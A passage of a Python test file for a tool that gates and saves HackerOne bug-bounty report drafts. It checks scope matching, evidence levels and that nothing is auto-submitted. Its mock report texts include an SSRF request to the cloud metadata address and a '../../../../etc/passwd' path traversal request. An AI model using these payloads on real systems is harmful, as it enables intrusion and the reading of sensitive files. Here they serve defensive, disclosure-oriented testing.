        json.dumps(
            {
                "has_z3_sat_witness": True,
                "poe_level": 3,
                "epistemic_status": "PROVEN_RUNTIME",
                "poc_verified_runtime": True,
                "has_independent_runtime_oracle": True,
                "verification_backend": "docker",
                "poc_transcript": "HTTP/1.1 200 OK\nPASS: SSRF reproduced",
                "taint_path": "req.body.url -> fetch(url)",
            }
        ),
        encoding="utf-8",
    )
    store.upsert_draft(
        HackerOneReportDraft(
            draft_id="H1-ACME-ZIP0002",
            fingerprint="zip0002fingerprint",
            program_handle="acme",
            title="SSRF in `fetch_remote`",
            weakness_cwe="CWE-918",
            severity_rating="high",
            epistemic_status="PROVEN_RUNTIME",
            evidence_lane="VERIFIED_EXPLOIT",
            poe_level=3,
            poc_verified_runtime=True,
            verification_backend="docker",
            poc_transcript="HTTP/1.1 200 OK\nPASS: SSRF reproduced",
            taint_path="req.body.url -> fetch(url)",
            asset_identifier="src/fetch.py:24",
            scope_match_status="in_scope",
            source_rule_id="ACME-SSRF-9",
            source_scanner="semgrep, bandit",
            vulnerability_information="## Summary\nSSRF via req.body.url without manifest.",
            impact="Internal read.",
            submit_url="https://hackerone.com/acme/reports/new",
            markdown_path=str(md_zip2),
        ),
        state="ready_to_submit",
        poc_verified_runtime=True,
        bundle_path=str(b_zip2),
    )

    api = _FakeApiClient(
        scopes_by_program={
            "acme": [
                {
                    "id": 10,
                    "asset_identifier": "https://github.com/acme/webapp",
                    "eligible_for_submission": True,
                }
            ]
        },
        intents=[{"id": "610001", "program_handle": "acme", "title": "SQLi in `query_user`"}],
        intent_details={
            "610001": {
                "data": {
                    "id": "610001",
                    "type": "report-intent",
                    "attributes": {
                        "title": "SQLi in `query_user`",
                        "description": "Unsanitized req.query.user_id reaches cursor.execute in https://github.com/acme/webapp (`CWE-89`).",
                        "severity_rating": "high",
                        "structured_scope_id": 10,
                        "weakness_id": 67,
                        "metadata": {
                            "has_deep_audit_evidence": True,
                            "poc_verified_runtime": True,
                            "has_independent_runtime_oracle": True,
                            "epistemic_status": "PROVEN_RUNTIME",
                            "poe_level": 3,
                            "verification_backend": "docker",
                            "poc_transcript": "HTTP/1.1 200 OK\nPASS: SQLi reproduced",
                            "taint_path": "req.query.user_id -> cursor.execute(sql)",
                        },
                    },
                    "relationships": {
                        "program": {"data": {"attributes": {"handle": "acme"}}},
                        "report": {"data": None},
                    },
                }
            }
        },
    )

    res = collect_eligible_portal_draft_candidates(
        program_handle="acme",
        reports_dir=tmp_path,
        include_api_intents=True,
        api_client=api,
        dry_run=False,
    )
    assert len(res["candidates"]) == 3
    required_files = (
        "README.md",
        "report.md",
        "source_evidence.txt",
        "verification_transcript.txt",
        "remediation.md",
        "metadata.json",
    )
    for cand in res["candidates"]:
        zip_name = Path(cand["attachment_zip_path"]).name
        assert zip_name.endswith("_verification.zip")
        body = cand["vulnerability_information"]
        assert "## Verification Archive Contents" in body
        assert zip_name in body
        for fname in required_files:
            assert fname in body


def test_select_dropdown_option_returns_false_when_no_option_matches(tmp_path: Path) -> None:
    from engine.portal_draft_sync import _select_dropdown_option

    page = _FakePage()
    page.elements = {
        '[data-testid*="asset" i]': [{"label": "asset-trigger"}],
        # Intentionally NO matching [role="option"] / li / button option!
    }
    matched = _select_dropdown_option(
        page,
        ('[data-testid*="asset" i]',),
        ("https://github.com/acme/missing-asset",),
    )
    assert matched is False


def test_unverified_portal_draft_does_not_persist_or_mark_saved(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    jp = _make_staged_json(
        h1_dir,
        "acme_unverified.json",
        program_handle="acme",
        report_id="H1-ACME-UNVER01",
        title="Unverified draft in `check_perm`",
        asset="src/perm.py:19",
    )
    db_path = h1_dir / "hackerone_tickets.db"
    store = HackerOneTicketStore(db_path)
    store.upsert_draft(
        HackerOneReportDraft(
            draft_id="H1-ACME-UNVER01",
            fingerprint="unver01fp",
            program_handle="acme",
            title="Unverified draft in `check_perm`",
            weakness_cwe="CWE-284",
            severity_rating="high",
            epistemic_status="PROVEN_RUNTIME",
            evidence_lane="VERIFIED_EXPLOIT",
            poe_level=3,
            poc_verified_runtime=True,
            verification_backend="docker",
            poc_transcript="HTTP/1.1 200 OK\nPASS: perm bypass reproduced",
            taint_path="req.body.role -> check_perm(role)",
            asset_identifier="src/perm.py:19",
            scope_match_status="in_scope",
            source_rule_id="ACME-PERM-1",
            source_scanner="semgrep",
            vulnerability_information="## Summary\nPerm bypass via req.body.role.",
            impact="Bypass.",
            submit_url="https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability",
        ),
        state="ready_to_submit",
    )

    new_url = "https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability"
    # Save draft clicks, but /bugs.json stays empty (not verified in portal!)
    elements = _standard_form_elements("https://hackerone.com/reports/900222", bugs_after=[])
    routes = {
        PORTAL_DRAFTS_URL: {"url": PORTAL_DRAFTS_URL, "body": "Drafts"},
        new_url: {"url": new_url, "body": "Report Form", "elements": elements},
    }
    page = _FakePage(routes=routes)
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)

    res = save_portal_drafts_via_cdp(
        program_handle="acme",
        reports_dir=tmp_path,
        include_api_intents=False,
        verify_in_portal=True,
        dry_run=False,
        cdp_connector=lambda _u: browser,
    )
    assert res["status"] == "completed"
    assert res["saved_count"] == 0
    item = res["results"][0]
    assert item["status"] == "unverified_portal_draft"
    assert item["portal_verified"] is False
    assert item["saved"] is False

    # Neither JSON nor SQLite ticket was marked saved
    ticket = store.get_ticket("H1-ACME-UNVER01")
    assert ticket is not None
    assert ticket["state"] == "ready_to_submit"
    assert ticket["site_draft_saved"] == 0
    saved_json = json.loads(jp.read_text(encoding="utf-8"))
    assert saved_json.get("portal_draft_saved") is not True


def test_rust_raw_string_with_unclosed_block_comment_marker_not_noise(tmp_path: Path) -> None:
    from engine.portal_draft_sync import _is_cstyle_comment_only_line

    rs_src = 'let a = r#"hello " /* unclosed"#;\nlet real_code = 1;\n'
    assert _is_cstyle_comment_only_line(rs_src, 1, ".rs") is False
    assert _is_cstyle_comment_only_line(rs_src, 2, ".rs") is False

    repo = tmp_path / "repo"
    (repo / "src").mkdir(parents=True)
    (repo / "src" / "lib.rs").write_text(rs_src, encoding="utf-8")
    h1_dir = tmp_path / "hackerone"
    _make_staged_json(
        h1_dir,
        "rust_valid.json",
        program_handle="acme",
        report_id="H1-ACME-RUST01",
        title="Integer wrap in `real_code`",
        asset="src/lib.rs:2",
        cwe="CWE-190",
    )
    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=False,
        repo_root=repo,
        dry_run=True,
    )
    assert res["skipped_noise_count"] == 0
    assert [c["candidate_id"] for c in res["candidates"]] == ["H1-ACME-RUST01"]


def test_list_my_reports_blocks_already_submitted_4292238(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    _make_staged_json(
        h1_dir,
        "vercel_4292238.json",
        program_handle="vercel",
        report_id="4292238",
        title="Cross-Project Authorization Bypass via params.worldEnv",
        asset="packages/web/app/server/workflow-server-actions.server.ts:484",
        cwe="CWE-639",
    )

    class _SubmittedApi(_FakeApiClient):
        def list_my_reports(self, *, limit: int = 100, max_pages: int = 3):
            assert limit == 100
            return [
                {
                    "id": "4292238",
                    "title": "Cross-Project Authorization Bypass via params.worldEnv",
                    "state": "triaged",
                    "program_handle": "vercel",
                }
            ]

    api = _SubmittedApi(scopes_by_program={}, intents=[], intent_details={})
    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=False,
        api_client=api,
        dry_run=True,
    )
    assert res["candidates"] == []
    assert res["skipped_duplicate_count"] == 1
    assert any(
        s.get("id") == "4292238" and s.get("status") == "skipped_already_submitted_report"
        for s in res["skipped"]
    )


def test_lean4_gate_blocks_legacy_overclaimed_and_unscoped_drafts(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    # 1. Pre-R5/R9 legacy overclaim: PROVEN_RUNTIME / poe_level=3 on static AST check
    _make_staged_json(
        h1_dir,
        "legacy_overclaim.json",
        program_handle="acme",
        report_id="H1-ACME-OVER1",
        title="Legacy AST overclaim in `parse_hdr`",
        asset="src/hdr.py:10",
        vuln_info=(
            "## Executive Summary\n`src/hdr.py:10` exhibits CWE-20.\n"
            "- **Epistemic Status**: `PROVEN_RUNTIME`\n"
            "- **Verification Tier**: `VERIFIED_EXPLOIT` (`poe_level=3`, draft_intel=`disabled_or_dry_run`)"
        ),
        extra={
            "epistemic_status": "PROVEN_RUNTIME",
            "poe_level": 3,
            "has_z3_sat_witness": False,
            "poc_verified_runtime": False,
            "has_independent_runtime_oracle": False,
            "verification_backend": "static_local_check",
            "poc_transcript": "",
            "taint_path": "",
        },
    )
    # 2. Missing structured_scope_id (blocked by Lean 4 DraftQualityGate)
    _make_staged_json(
        h1_dir,
        "legacy_unscoped.json",
        program_handle="acme",
        report_id="H1-ACME-UNSCOPED",
        title="Unscoped finding in `handle_req`",
        asset="src/req.py:22",
        extra={"structured_scope_id": None, "eligible_for_submission": False},
    )
    # 3. Single-detector claiming PoE=2 without Z3/runtime corroboration (blocked by unsubstantiated/R3 gate)
    _make_staged_json(
        h1_dir,
        "legacy_uncorroborated.json",
        program_handle="acme",
        report_id="H1-ACME-SINGLE",
        title="Uncorroborated finding in `check_mac`",
        asset="src/mac.py:33",
        extra={
            "detected_by": ["semgrep"],
            "has_z3_sat_witness": False,
            "poe_level": 2,
            "epistemic_status": "PROVEN_STATIC_INVARIANT",
            "poc_verified_runtime": False,
            "has_independent_runtime_oracle": False,
            "verification_backend": "static_local_check",
            "poc_transcript": "",
            "attacker_entry_point": "HTTP header",
            "verification_transcript": "ast ok",
        },
    )
    # 4. Valid post-R5/R9 corroborated, in-scope draft
    _make_staged_json(
        h1_dir,
        "valid_modern.json",
        program_handle="acme",
        report_id="H1-ACME-VALID99",
        title="Verified path traversal in `extract_zip`",
        asset="src/zip_util.py:44",
    )

    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=False,
        enforce_lean4_gate=True,
        dry_run=True,
    )
    assert res["skipped_unsubstantiated_count"] >= 1
    assert res["skipped_lean4_count"] >= 1
    assert res["skipped_unsubstantiated_count"] + res["skipped_lean4_count"] == 3
    assert [c["candidate_id"] for c in res["candidates"]] == ["H1-ACME-VALID99"]
    assert res["candidates"][0]["lean4_quality_gate"]["passed"] is True


def test_hackerone_api_resolve_program_id_map_and_list_report_intents(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import urllib.request
    from engine.hackerone_porter import HackerOneApiClient

    class _FakeResp:
        def __init__(self, data: dict) -> None:
            self._raw = json.dumps(data).encode("utf-8")

        def read(self) -> bytes:
            return self._raw

        def __enter__(self) -> "_FakeResp":
            return self

        def __exit__(self, *_exc) -> bool:
            return False

    program_calls = 0

    def _fake_urlopen(req: urllib.request.Request, timeout: float = 12.0) -> _FakeResp:
        nonlocal program_calls
        url = req.full_url
        if "hackers/programs?" in url:
            program_calls += 1
            return _FakeResp(
                {
                    "data": [
                        {"id": "2060", "type": "program", "attributes": {"handle": "IBM"}},
                        {"id": "1382", "type": "program", "attributes": {"handle": "shopify"}},
                    ],
                    "links": {},
                }
            )
        if "hackers/report_intents?" in url:
            return _FakeResp(
                {
                    "data": [
                        {
                            "id": "502004",
                            "type": "report-intent",
                            "attributes": {"title": "SSRF in mcp-composer", "state": "ready_to_submit"},
                            "relationships": {"program": {"data": {"id": "2060", "type": "program"}}},
                        }
                    ],
                    "links": {},
                }
            )
        raise AssertionError(f"Unexpected URL: {url}")

    monkeypatch.setattr(urllib.request, "urlopen", _fake_urlopen)
    cli = HackerOneApiClient(username="researcher", api_token="tok_test", bypass_rate_limit=True)

    id_map = cli.resolve_program_id_map()
    assert id_map == {"2060": "ibm", "1382": "shopify"}
    # Cached on subsequent calls
    assert cli.resolve_program_id_map() == {"2060": "ibm", "1382": "shopify"}
    assert program_calls == 1

    intents = cli.list_report_intents(limit=25)
    assert len(intents) == 1
    assert intents[0]["id"] == "502004"
    assert intents[0]["program_id"] == "2060"
    assert intents[0]["program_handle"] == "ibm"


def test_umbrella_other_scope_matching_and_fail_closed_invariants() -> None:
    from engine.hackerone_porter import match_repo_or_url_to_structured_scope

    ibm_scopes = [
        {
            "id": "10735",
            "type": "structured-scope",
            "attributes": {
                "asset_type": "OTHER",
                "asset_identifier": "IBM Products",
                "eligible_for_submission": True,
                "eligible_for_bounty": True,
                "instruction": "All IBM open-source products unless listed out of scope.",
            },
        },
        {
            "id": "10736",
            "type": "structured-scope",
            "attributes": {
                "asset_type": "OTHER",
                "asset_identifier": "IBM Legacy Hardware",
                "eligible_for_submission": False,
                "eligible_for_bounty": False,
                "instruction": "Out of scope.",
            },
        },
    ]

    # Matches IBM/mcp-composer to [10735] IBM Products when program_handle="ibm"
    matched = match_repo_or_url_to_structured_scope(
        ibm_scopes,
        github_url="https://github.com/IBM/mcp-composer",
        program_handle="ibm",
    )
    assert matched is not None
    assert matched["id"] == 10735
    assert matched["asset_identifier"] == "IBM Products"

    # Unrelated third-party org MUST fail closed
    assert (
        match_repo_or_url_to_structured_scope(
            ibm_scopes,
            github_url="https://github.com/other-org/unrelated-tool",
            program_handle="ibm",
        )
        is None
    )

    # Program with explicit SOURCE_CODE / github.com/* scopes MUST fail closed for unlisted repos
    explicit_src_scopes = [
        {
            "id": "2001",
            "type": "structured-scope",
            "attributes": {
                "asset_type": "SOURCE_CODE",
                "asset_identifier": "https://github.com/ibm/listed-repo",
                "eligible_for_submission": True,
            },
        },
        ibm_scopes[0],
    ]
    assert (
        match_repo_or_url_to_structured_scope(
            explicit_src_scopes,
            github_url="https://github.com/IBM/unlisted-repo",
            program_handle="ibm",
        )
        is None
    )

    # Explicit eligible_for_submission=False MUST fail closed even with OTHER scope present
    anthropic_scopes = [
        {
            "id": "104",
            "type": "structured-scope",
            "attributes": {
                "asset_type": "SOURCE_CODE",
                "asset_identifier": "https://github.com/modelcontextprotocol",
                "eligible_for_submission": False,
            },
        },
        {
            "id": "101",
            "type": "structured-scope",
            "attributes": {
                "asset_type": "OTHER",
                "asset_identifier": "Anthropic Products",
                "eligible_for_submission": True,
            },
        },
    ]
    assert (
        match_repo_or_url_to_structured_scope(
            anthropic_scopes,
            github_url="https://github.com/modelcontextprotocol/servers",
            program_handle="anthropic",
        )
        is None
    )


def test_api_intents_resolve_program_id_deep_audit_and_zero_silent_drops(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr("engine.portal_draft_sync._find_local_repos_cache_checkout", lambda _u: None)
    deep_ssrf_desc = (
        "## Summary\n"
        "Server-Side Request Forgery (SSRF) in Relevant Products/Components: IBM/mcp-composer (`CWE-918`).\n"
        "The user-supplied `endpoint_url` parameter reaches `src/mcp_composer/proxy.py:88` without scheme/CIDR validation.\n\n"
        "## Root Cause Analysis\n"
        "In `src/mcp_composer/proxy.py:88`, `fetch_upstream(endpoint_url)` passes attacker-controlled target URLs "
        "directly into an outbound HTTP request handler, enabling access to link-local metadata endpoints.\n\n"
        "## Steps to Reproduce\n"
        "1. Start `mcp-composer` locally.\n"
        "2. Send request using Python:\n"
        "```python\n"
        "import httpx\n"
        "httpx.post('http://127.0.0.1:8080/proxy', json={'endpoint_url': 'http://169.254.169.254/latest/meta-data/'})\n"
        "```\n\n"
        "## Impact\n"
        "Allows reading internal cloud metadata and probing loopback services.\n"
        + ("Detailed architectural trace and mitigation guidance. " * 35)
    )
    assert len(deep_ssrf_desc) >= 1500

    deep_trav_rt_desc = (
        "## Summary\n"
        "Arbitrary file read via Path Traversal in `IBM/mcp-composer` at `src/mcp_composer/files.py:41` (`CWE-22`).\n"
        "Attacker-controlled `req.query.name` reaches `fs.readFileSync(name)` without path canonicalization.\n\n"
        "## Steps to Reproduce\n"
        "1. Send HTTP request `GET /files?name=../../../../etc/passwd` (`req.query.name`).\n\n"
        "## Verification Transcript\n"
        "```text\n"
        "HTTP/1.1 200 OK\n"
        "root:x:0:0:root:/root:/bin/bash\n"
        "```\n"
        + ("Confirmed traversal boundary across archive extraction path. " * 35)
    )
    assert len(deep_trav_rt_desc) >= 1500

    class _RichApi(_FakeApiClient):
        def resolve_program_id_map(self, *, max_pages: int = 10):
            return {"2060": "ibm", "1382": "shopify"}

        def resolve_weakness_id(self, handle: str, weakness_cwe: str):
            if handle == "ibm" and weakness_cwe.lower() == "cwe-918":
                return 68
            if handle == "ibm" and weakness_cwe.lower() == "cwe-22":
                return 19
            return None

        def list_my_reports(self, *, limit: int = 100, max_pages: int = 3):
            return [
                {
                    "id": "4236500",
                    "title": "Memory exhaustion in Shopify/function-runner",
                    "state": "triaged",
                    "program_handle": "shopify",
                }
            ]

    api = _RichApi(
        scopes_by_program={
            "ibm": [
                {
                    "id": 10735,
                    "asset_type": "OTHER",
                    "asset_identifier": "IBM Products",
                    "eligible_for_submission": True,
                    "eligible_for_bounty": True,
                    "instruction": "IBM open source repositories.",
                }
            ],
            "shopify": [
                {
                    "id": 2001,
                    "asset_type": "OTHER",
                    "asset_identifier": "Shopify Core",
                    "eligible_for_submission": True,
                }
            ],
        },
        intents=[
            {"id": "502004", "program_handle": "", "program_id": "2060", "state": "ready_to_submit", "title": "SSRF in IBM/mcp-composer"},
            {"id": "502005", "program_handle": "", "program_id": "2060", "state": "ready_to_submit", "title": "Path traversal in IBM/mcp-composer"},
            {"id": "461978", "program_handle": "", "program_id": "1382", "state": "ready_to_submit", "title": "OOM in function-runner"},
            {"id": "900001", "program_handle": "", "program_id": "2060", "state": "open", "title": "Report Intent #900001"},
            {"id": "900002", "program_handle": "", "program_id": "999999", "state": "open", "title": "Unknown prog"},
        ],
        intent_details={
            "502004": {
                "data": {
                    "id": "502004",
                    "type": "report-intent",
                    "attributes": {
                        "title": "SSRF in IBM/mcp-composer via unvalidated endpoint_url",
                        "description": deep_ssrf_desc,
                        "severity_rating": "high",
                        "state": "ready_to_submit",
                        "weakness_id": None,
                        "structured_scope_id": None,
                    },
                    "relationships": {
                        "program": {"data": {"id": "2060", "type": "program"}},
                        "report": {"data": None},
                    },
                }
            },
            "502005": {
                "data": {
                    "id": "502005",
                    "type": "report-intent",
                    "attributes": {
                        "title": "Path Traversal in IBM/mcp-composer file handler",
                        "description": deep_trav_rt_desc,
                        "severity_rating": "high",
                        "state": "ready_to_submit",
                        "weakness_id": None,
                        "structured_scope_id": None,
                        "metadata": {
                            "verification_backend": "docker",
                            "poc_verified_runtime": True,
                            "has_independent_runtime_oracle": True,
                            "epistemic_status": "PROVEN_RUNTIME",
                            "poe_level": 3,
                            "taint_path": "req.query.name -> fs.readFileSync(name)",
                        },
                    },
                    "relationships": {
                        "program": {"data": {"id": "2060", "type": "program"}},
                        "report": {"data": None},
                    },
                }
            },
            "461978": {
                "data": {
                    "id": "461978",
                    "type": "report-intent",
                    "attributes": {
                        "title": "Wasmtime memory exhaustion in Shopify/function-runner",
                        "description": "Submitted as report 4236500.",
                        "state": "submitted",
                    },
                    "relationships": {
                        "program": {"data": {"id": "1382", "type": "program"}},
                        "report": {"data": {"id": "4236500", "type": "report"}},
                    },
                }
            },
            "900001": {
                "data": {
                    "id": "900001",
                    "type": "report-intent",
                    "attributes": {
                        "title": "Report Intent #900001",
                        "description": "Too short.",
                        "state": "open",
                    },
                    "relationships": {
                        "program": {"data": {"id": "2060", "type": "program"}},
                        "report": {"data": None},
                    },
                }
            },
            "900002": {
                "data": {
                    "id": "900002",
                    "type": "report-intent",
                    "attributes": {
                        "title": "Unresolved program handle",
                        "description": "Body text.",
                        "state": "open",
                    },
                    "relationships": {
                        "program": {"data": {"id": "999999", "type": "program"}},
                        "report": {"data": None},
                    },
                }
            },
        },
    )

    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=True,
        api_client=api,
        enforce_lean4_gate=True,
        dry_run=False,
    )
    by_cand = {c["candidate_id"]: c for c in res["candidates"]}
    # Under R3, 502004 (deep_audit without runtime PoC) is blocked, while 502005 (verified runtime PoC + untrusted taint) passes!
    assert set(by_cand.keys()) == {"intent:502005"}
    assert res["skipped_unsubstantiated_count"] >= 1

    c_trav = by_cand["intent:502005"]
    assert c_trav["program_handle"] == "ibm"
    assert c_trav["structured_scope_id"] == 10735
    assert c_trav["asset_identifier"] == "IBM Products"
    assert c_trav["weakness_id"] == 19
    assert c_trav["epistemic_status"] == "PROVEN_RUNTIME"
    assert c_trav["poe_level"] == 3
    assert c_trav["has_independent_runtime_oracle"] is True
    assert Path(c_trav["attachment_zip_path"]).is_file()
    assert "## Verification Archive Contents" in c_trav["vulnerability_information"]
    assert c_trav["lean4_quality_gate"]["passed"] is True

    skipped_by_id = {s.get("id"): s for s in res["skipped"]}
    assert skipped_by_id["502004"]["status"] in ("blocked_missing_runtime_poc", "blocked_missing_untrusted_taint")
    assert skipped_by_id["461978"]["status"] == "skipped_already_submitted_report"
    assert skipped_by_id["900001"]["status"] == "skipped_incomplete_intent"
    assert skipped_by_id["900002"]["status"] == "skipped_unresolved_program_handle"


def test_cdp_auto_save_without_save_draft_button_never_clicks_submit(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    _make_staged_json(
        h1_dir,
        "acme_autosave.json",
        program_handle="acme",
        report_id="H1-ACME-AUTO01",
        title="Authorization bypass in `check_scope`",
        asset="src/scope.py:15",
    )
    new_url = "https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability"

    def _on_fill_title(value: str) -> None:
        return None

    class _AutoSavePage(_FakePage):
        def wait_for_timeout(self, ms: int) -> None:
            if self.filled and "Draft saved" not in self.body_text:
                self.body_text += "\nDraft saved"
                self.bugs_json_payload = {
                    "bugs": [
                        {
                            "id": "901234",
                            "title": "Authorization bypass in `check_scope`",
                            "program_handle": "acme",
                            "state": "Draft",
                            "substate": "editing",
                        }
                    ]
                }

    elements = {
        'input[name*="title"]': [{"label": "title"}],
        'textarea[name*="vulnerability_information"]': [{"label": "vuln_info"}],
        'textarea[name*="impact"]': [{"label": "impact"}],
        'input[type="file"]': [{"label": "file"}],
        'button:has-text("Submit report")': [{"text": "Submit report"}],
    }
    page = _AutoSavePage(
        routes={
            PORTAL_DRAFTS_URL: {"url": PORTAL_DRAFTS_URL, "body": "My Drafts"},
            new_url: {"url": new_url, "body": "Classic form", "elements": elements},
        }
    )
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)

    res = save_portal_drafts_via_cdp(
        program_handle="acme",
        reports_dir=tmp_path,
        include_api_intents=False,
        verify_in_portal=True,
        dry_run=False,
        cdp_connector=lambda _u: browser,
    )
    assert res["status"] == "completed"
    assert res["saved_count"] == 1
    assert res["auto_submitted"] is False
    assert "Submit report" not in page.clicks
    assert res["results"][0]["auto_saved"] is True
    assert res["results"][0]["clicked_save_draft"] is False
    assert res["results"][0]["remote_report_id"] == "901234"


def test_prose_lines_extraction_and_no_line1_license_header_false_noise(tmp_path: Path) -> None:
    from engine.portal_draft_sync import _extract_file_and_line, _run_noise_filter

    repo = tmp_path / "repo"
    cat_dir = repo / "modules" / "mcp_composer" / "src" / "mcp_composer" / "core" / "tools" / "catalog"
    util_dir = repo / "modules" / "mcp_composer" / "src" / "mcp_composer" / "core" / "utils"
    cat_dir.mkdir(parents=True)
    util_dir.mkdir(parents=True)

    # Line 1 is a license header comment; line 151 is real vulnerable code
    (cat_dir / "skill_catalog_mcp.py").write_text(
        "# Copyright 2026 IBM\n" + ("\n" * 149) + "def fetch_skill(url):\n    return httpx.get(url)\n",
        encoding="utf-8",
    )
    (util_dir / "outbound_url.py").write_text(
        "# Copyright 2026 IBM\ndef validate(u):\n    return u\n",
        encoding="utf-8",
    )
    (repo / "types.py").write_text(
        "\n" * 1411 + '"""\nDocstring-only at line 1413\n"""\n',
        encoding="utf-8",
    )

    desc_502004 = (
        "## Affected Files\n"
        "- `modules/mcp_composer/src/mcp_composer/core/tools/catalog/skill_catalog_mcp.py` (lines 151–171, 386–445, 496–712)\n"
        "- Helper `modules/mcp_composer/src/mcp_composer/core/utils/outbound_url.py` lacks SSRF guard.\n"
    )
    cand_502004 = {
        "asset_identifier": "IBM Products",
        "title": "SSRF in skill_catalog_mcp",
        "vulnerability_information": desc_502004,
    }
    extracted_file, extracted_line = _extract_file_and_line(cand_502004)
    assert extracted_file == "modules/mcp_composer/src/mcp_composer/core/tools/catalog/skill_catalog_mcp.py"
    assert extracted_line == 151
    assert _run_noise_filter(cand_502004, repo) is None

    # Bare prose mention without any line number must NOT trigger line-1 comment noise
    cand_bare = {
        "asset_identifier": "IBM Products",
        "title": "SSRF in outbound_url",
        "vulnerability_information": "See `modules/mcp_composer/src/mcp_composer/core/utils/outbound_url.py` for details.",
    }
    bare_file, bare_line = _extract_file_and_line(cand_bare)
    assert bare_file == "modules/mcp_composer/src/mcp_composer/core/utils/outbound_url.py"
    assert bare_line == 0
    assert _run_noise_filter(cand_bare, repo) is None

    # Explicit line reference on docstring-only line (`types.py:1413`) MUST still be filtered as noise
    noise_res = _run_noise_filter({"asset": "types.py:1413", "title": "Docstring hit"}, repo)
    assert noise_res == "filtered_noise_comment_or_docstring:types.py:1413"


def test_create_draft_button_guard_impact_extraction_and_live_dom_selectors(tmp_path: Path) -> None:
    from engine.hackerone_porter import is_safe_save_draft_button_label, is_safe_submit_report_button_label
    from engine.portal_draft_sync import _extract_impact_from_body

    assert is_safe_save_draft_button_label("Create Draft") is True
    assert is_safe_save_draft_button_label("Create draft") is True
    assert is_safe_save_draft_button_label("Save draft") is True
    assert is_safe_save_draft_button_label("Update draft") is True
    assert is_safe_save_draft_button_label("Submit Report") is False
    assert is_safe_save_draft_button_label("Submit") is False
    assert is_safe_save_draft_button_label("Create report") is False
    assert is_safe_submit_report_button_label("Create Draft") is False

    imp_inline = _extract_impact_from_body(
        "## Summary\nSSRF bug.\n\n**Impact:** Allows probing internal cloud metadata endpoints.\n\n## Remediation\nValidate URLs.",
        title="SSRF",
    )
    assert "internal cloud metadata" in imp_inline

    imp_heading = _extract_impact_from_body(
        "## Summary\nPath traversal.\n\n## Impact\nArbitrary host file read via crafted path.\n\n## Verification Archive Contents\nzip",
        title="Traversal",
    )
    assert "Arbitrary host file read" in imp_heading

    # Verify live HackerOne classic DOM selectors & Create Draft flow
    h1_dir = tmp_path / "hackerone"
    _make_staged_json(
        h1_dir,
        "ibm_live_dom.json",
        program_handle="ibm",
        report_id="H1-IBM-LIVEDOM1",
        title="SSRF in skill_catalog_mcp",
        asset="src/skill_catalog_mcp.py:151",
        cwe="CWE-918",
        extra={
            "structured_scope_id": 10735,
            "structured_scope_asset": "IBM Products",
            "impact": "",
        },
    )
    new_url = "https://hackerone.com/ibm/reports/new?type=team&report_type=vulnerability"
    saved_url = "https://hackerone.com/reports/991122"

    def _on_create_draft(page: _FakePage) -> None:
        page.url = saved_url
        page.body_text += "\nDraft saved"
        page.bugs_json_payload = {
            "bugs": [
                {
                    "id": "991122",
                    "title": "SSRF in skill_catalog_mcp",
                    "program_handle": "ibm",
                    "state": "Draft",
                    "substate": "editing",
                }
            ]
        }

    elements = {
        'input[aria-label="Search Assets"]': [{"label": "search-assets"}],
        'button:has-text("IBM Products")': [{"text": "IBM Products\nCritical"}],
        'input[aria-label*="Search Weakness" i]': [{"label": "search-weakness"}],
        'button:has-text("CWE-918")': [
            {"text": "Legacy SSRF (CWE-918) - not accepting reports for this weakness"},
            {"text": "Server-Side Request Forgery (SSRF)(CWE-918)"},
        ],
        'button:has-text("High")': [{"text": "IBM Products\nHigh"}],
        "#report_title": [{"label": "report_title"}],
        "#report_vulnerability_information": [{"label": "report_vuln"}],
        "#report_impact": [{"label": "report_impact"}],
        'input[type="file"]': [{"label": "file"}],
        'button:has-text("Create Draft")': [{"text": "Create Draft", "on_click": _on_create_draft}],
        'button:has-text("Submit Report")': [{"text": "Submit Report"}],
    }
    page = _FakePage(
        routes={
            PORTAL_DRAFTS_URL: {"url": PORTAL_DRAFTS_URL, "body": "Drafts"},
            new_url: {"url": new_url, "body": "Report Form", "elements": elements},
        }
    )
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)

    res = save_portal_drafts_via_cdp(
        program_handle="ibm",
        reports_dir=tmp_path,
        include_api_intents=False,
        verify_in_portal=True,
        dry_run=False,
        cdp_connector=lambda _u: browser,
    )
    assert res["status"] == "completed"
    assert res["saved_count"] == 1
    assert res["auto_submitted"] is False
    assert "Create Draft" in page.clicks
    assert "Submit Report" not in page.clicks
    assert "IBM Products\nCritical" in page.clicks
    assert "Server-Side Request Forgery (SSRF)(CWE-918)" in page.clicks
    assert "Legacy SSRF (CWE-918) - not accepting reports for this weakness" not in page.clicks
    assert "IBM Products\nHigh" not in page.clicks
    assert "#report_title" in page.filled
    assert "#report_vulnerability_information" in page.filled
    assert "#report_impact" in page.filled
    assert res["results"][0]["remote_report_id"] == "991122"
    assert res["results"][0]["portal_draft_url"] == "https://hackerone.com/reports/991122"


def test_fetch_live_portal_drafts_text_row_fallback_and_dup_prevention(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr("engine.portal_draft_sync._find_local_repos_cache_checkout", lambda _u: None)
    from engine.portal_draft_sync import _fetch_live_portal_drafts, _titles_match

    inbox_text = (
        "Drafts\n"
        "less than a minute ago\n"
        "#4315273\n"
        "Path Traversal in CatalogLocalFileAdapter allowing arbitrary host file read...\n"
        "To: IBM\n"
    )
    page = _FakePage(
        routes={
            PORTAL_DRAFTS_URL: {
                "url": PORTAL_DRAFTS_URL,
                "body": inbox_text,
                "bugs_json": {"bugs": []},
            }
        }
    )
    drafts, gate = _fetch_live_portal_drafts(page)
    assert gate is None
    assert len(drafts) == 1
    assert drafts[0]["id"] == "4315273"
